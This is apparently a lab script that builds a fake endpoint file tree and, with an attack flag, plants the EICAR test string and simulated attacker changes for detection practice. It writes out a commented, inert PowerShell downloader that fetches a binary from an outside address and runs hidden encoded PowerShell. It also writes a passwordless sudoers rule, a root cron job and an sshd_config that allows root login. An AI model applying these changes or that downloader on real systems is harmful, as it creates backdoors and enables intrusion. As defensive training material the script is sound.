#!/usr/bin/env python3
"""Build a fake endpoint file tree for lab 03-06 and (with --attack) apply the 'attacker' changes.

  ROOT/etc/ssh/sshd_config, ROOT/etc/sudoers.d/, ROOT/etc/cron.d/backup, ROOT/home/ops/Downloads/, ROOT/var/tmp/
  --attack: drops EICAR into var/tmp and Downloads, a 3 KB PowerShell downloader variant (inert, never executed) into
            var/tmp, a sudoers file, a cron job, and edits sshd_config
Usage: python3 build_endpoint.py ROOT [--attack]
"""
from __future__ import annotations

import sys
from pathlib import Path

EICAR = r"X5O!P%@AP[4\PZX54(P^)7CC)7}$" + r"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
VARIANT = ("# LAB SAMPLE - inert downloader variant for rule tuning. Never executed by the lab.\n"
           "$c = New-Object System.Net.Http.HttpClient\n"
           "# $b = $c.GetByteArrayAsync('http://203.0.113.50/p.bin').Result\n"
           "# [IO.File]::WriteAllBytes(\"$env:APPDATA\\p.exe\", $b)\n"
           "# Start-Process powershell -ArgumentList '-nop -w hidden -enc ...'\n"
           + "# padding to look like a real script\n" * 80)


def main() -> None:
    if len(sys.argv) < 2:
        sys.exit(__doc__)
    r = Path(sys.argv[1])
    for d in ("etc/ssh", "etc/sudoers.d", "etc/cron.d", "home/ops/Downloads", "var/tmp"):
        (r / d).mkdir(parents=True, exist_ok=True)
    if "--attack" not in sys.argv:
        (r / "etc/ssh/sshd_config").write_text("PermitRootLogin no\nPasswordAuthentication no\n")
        (r / "etc/cron.d/backup").write_text("0 2 * * * root /usr/local/bin/backup.sh\n")
        print(f"clean endpoint tree at {r}")
        return
    (r / "var/tmp/.cache-upd.com").write_text(EICAR)
    (r / "home/ops/Downloads/eicar.com").write_text(EICAR)
    (r / "var/tmp/upd.ps1").write_text(VARIANT)
    (r / "etc/sudoers.d/90-ops").write_text("ops ALL=(ALL) NOPASSWD:ALL\n")
    (r / "etc/cron.d/sync").write_text("*/5 * * * * root /var/tmp/upd.sh\n")
    (r / "etc/ssh/sshd_config").write_text("PermitRootLogin yes\nPasswordAuthentication yes\n")
    print(f"attack applied to {r}: 6 changes")


if __name__ == "__main__":
    main()
